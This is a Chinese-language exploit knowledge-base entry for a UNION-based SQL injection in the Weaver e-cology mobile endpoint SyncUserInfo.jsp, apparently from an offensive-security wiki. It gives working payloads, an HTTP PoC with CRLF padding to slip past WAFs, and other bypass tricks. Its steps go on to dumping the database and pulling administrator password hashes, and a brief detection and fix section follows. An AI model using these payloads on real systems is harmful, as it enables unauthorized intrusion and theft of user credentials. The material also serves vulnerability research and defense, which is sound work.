---
id: web-generic-sqli-weaver-mobile-syncuserinfo-useridentifiers
title: 泛微 /mobile/plugin/SyncUserInfo.jsp 的 userIdentifiers 直拼 where id in()：闭合括号后 UNION SELECT 把 user() 放进 email 列回显
type: scenario
domain: web
path: web/generic/sqli
technique: weaver-mobile-syncuserinfo-useridentifiers-union-sqli
tags:
- java
- sqli
- weaver
- ecology
- mobile
- union
- waf-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V975
  verified_at: '2026-11-20T21:04:01+08:00'
  notes: 已对照原文及5张图核对：入口/拼接 SQL/8 列 UNION/CRLF 填充一致；已修正列位映射——union 第5列为 email（案例响应 email=root@localhost，loginpass=3），标题/原理/PoC 示例同步更正；未在实机复现，原文未给固定版本号故未设 affected_versions
url: /docs/web/generic/sqli/web-generic-sqli-weaver-mobile-syncuserinfo-useridentifiers/
draft: false
kb_aliases:
- SyncUserInfo.jsp SQL 注入
- userIdentifiers 注入
- hrmresource where id in 注入
- 泛微移动端 UNION 注入
- CRLF 填充 WAF 绕过
- email 列回显 user()
---

## 一句话结论

泛微 e-cology 移动端 `/mobile/plugin/SyncUserInfo.jsp` 把请求参数 `userIdentifiers` 原样传给 `ps.syncUserInfo()`，实现里拼成 `select id,loginid,password,lastname,email,mobile,workcode,status from hrmresource where id in(<userIdentifiers>)`；攻击者用 `)` 闭合 `in(`、追加 `union select 1,2,3,4,user(),6,7,8 order by 8#`，第 5 列对应 `email`，会在返回 JSON 的 `email` 字段回显数据库用户（案例中 union 行 `loginpass` 为第 3 列的值 `3`），完成联合注入。原文 PoC 在 `union` 前塞入大量 CRLF，可用于绕过按长度/关键字检测的 WAF。

## 原理

- **入口**：`SyncUserInfo.jsp` 中 `<jsp:useBean id="ps" class="weaver.mobile.plugin.ecology.service.PluginServiceImpl" .../>`，随后 `String userIdentifiers=Util.null2String(fu.getParameter("userIdentifiers")); List userList=ps.syncUserInfo(userIdentifiers);`，把参数直接交给业务方法。
- **拼接点**：`PluginServiceImpl.syncUserInfo(String var1)` 内 `String var3 = "select id,loginid,password,lastname,email,mobile,workcode,status from hrmresource where id in(" + var1 + ")";` 再 `RecordSet.execute(var3)`，参数未参数化、未做数字/逗号白名单。
- **为什么能 UNION**：`where id in(...)` 是 8 列查询（id、loginid、password、lastname、email、mobile、workcode、status），攻击者先传 `1,2)` 闭合 `in(` 与原 SQL，再 `union select` 提供同列数的结果；`order by 8` 确认列数并用 `#` 注释剩余部分。列序为 id(1)、loginid(2)、password(3)、lastname(4)、email(5)、mobile(6)、workcode(7)、status(8)：`password` 是第 3 列、映射 JSON 的 `loginpass`，`email` 是第 5 列、映射 JSON 的 `email`；把 `user()` 放在第 5 列即在其回显（案例响应 union 行 `"email":"root@localhost"`）。
- **CRLF 填充的作用**：PoC 在 `)` 与 `union` 之间放入大量 `%0a%0d`。这类填充常用来绕过只检查前 N 字节、按关键字匹配或限制请求长度的 WAF/过滤逻辑；即使没有 WAF，多行空白也不改变 SQL 语义，属于低成本的绕过/探测手段。
- **响应结构**：接口返回 `{"userlist":[{"id":"...","logind":"...","loginpass":"...","email":"...","status":"..."}]}`，注入成功后 union 行的 `email` 即为 `user()` 的结果（案例 `root@localhost`，同一行 `loginpass` 为 `3`），可直接判断注入是否成功。
- **版本**：原文称该注入在最新版本已修复，未给出具体版本号，因此不标注受影响区间；测试时以实际返回为准。

## 触发条件

- 目标为存在该接口的泛微 e-cology 移动端版本，`/mobile/plugin/SyncUserInfo.jsp` 可访问。
- 接口对 `userIdentifiers` 未做类型/格式校验，直接拼进 `where id in()`。
- 数据库为 MySQL（`user()`/`#` 语法）或可替换为对应数据库函数；接口返回 JSON 且包含映射列。
- 有 WAF 时需要在 `union` 前加入填充或使用其它等价语法；测试须授权并控制请求量。

## 利用步骤

1. 访问 `/mobile/plugin/SyncUserInfo.jsp?userIdentifiers=1`，确认返回 JSON `userlist`（正常基线）。
2. 传 `userIdentifiers=1,2)` 观察是否闭合成功（SQL 语法变化导致的报错/空结果）。
3. 构造 UNION：`1,2) union select 1,2,3,4,user(),6,7,8 order by 8#`，URL 编码后发送；响应 union 行的 `email` 应为数据库用户（第 3 列 `loginpass` 为 `3`）。
4. 若要绕过 WAF，在 `)` 与 `union` 之间插入大量 `%0a%0d`（原文 PoC 做法），或调整大小写/注释/等价函数。
5. 将 `user()` 替换为 `database()`、`version()` 或子查询（如从其它表取管理员哈希），按列位回显。
6. 保存请求与响应；如需拖库，控制速率，避免影响业务。

## PoC

```http
GET /mobile/plugin/SyncUserInfo.jsp?userIdentifiers=1,2%29%0a%0d%0a%0d...%0a%0dunion%20select%201%2C2%2C3%2C4%2Cuser()%2C6%2C7%2C8%20order%20by%208%23 HTTP/1.1
Host: target
```

```text
# 简化后的核心 payload（未含 WAF 填充）
userIdentifiers=1,2) union select 1,2,3,4,user(),6,7,8 order by 8#
```

```json
{"userlist":[{"logind":"2","workcode":"7","isadmin":"0","name":"4","loginpass":"3","mobile":"6","id":"1","email":"root@localhost","status":"0"}]}
```

## 变体与关联

- **列位映射**：8 列为 `id/loginid/password/lastname/email/mobile/workcode/status`，第 3 列 `password` 映射 `loginpass`、第 5 列 `email` 映射 `email`；把 `user()` 放在第 5 列即在 `email` 回显，放第 3 列则在 `loginpass` 回显，其它列同理可映射任意表达式。
- **WAF 绕过**：大量 CRLF/空白填充、`union%0aall%0aselect`、大小写混写、`/*!50000union*/` 等；原文用 CRLF 填充。
- **泛微其它注入**：见 [[web-generic-sqli-weaver-e9-filedownloadlocation-union-file-read]]、[[web-generic-sqli-weaver-e9-doc-out-more-list-boolean-blind]]、[[web-generic-sqli-weaver-mobile-workflowcentertree-node]]。
- **无回显场景**：若接口不回显或列映射变化，改用布尔/时间盲注；`order by` 先确定列数。
- **边界**：参数被强制 `intval`/正则白名单、SQL 改为预编译、接口下线或鉴权时，本链不成立。

## 检测与防御

- **修复**：`userIdentifiers` 按逗号拆分成整数数组后逐个绑定参数，或使用预编译 `IN (?,?,...)`；升级修复版本。
- **加固**：移动端接口统一鉴权；限制单次 `userIdentifiers` 的长度与条目数；WAF 不只看长度/关键字，需做语法归一化。
- **检测**：参数中出现 `)`、`union`、`select`、`#`、超长 CRLF/空白；`email`/`loginpass` 等 JSON 字段返回 `user()`/`database()` 形态的字符串；同一会话高频请求该 JSP；数据库慢查询/联合查询特征。
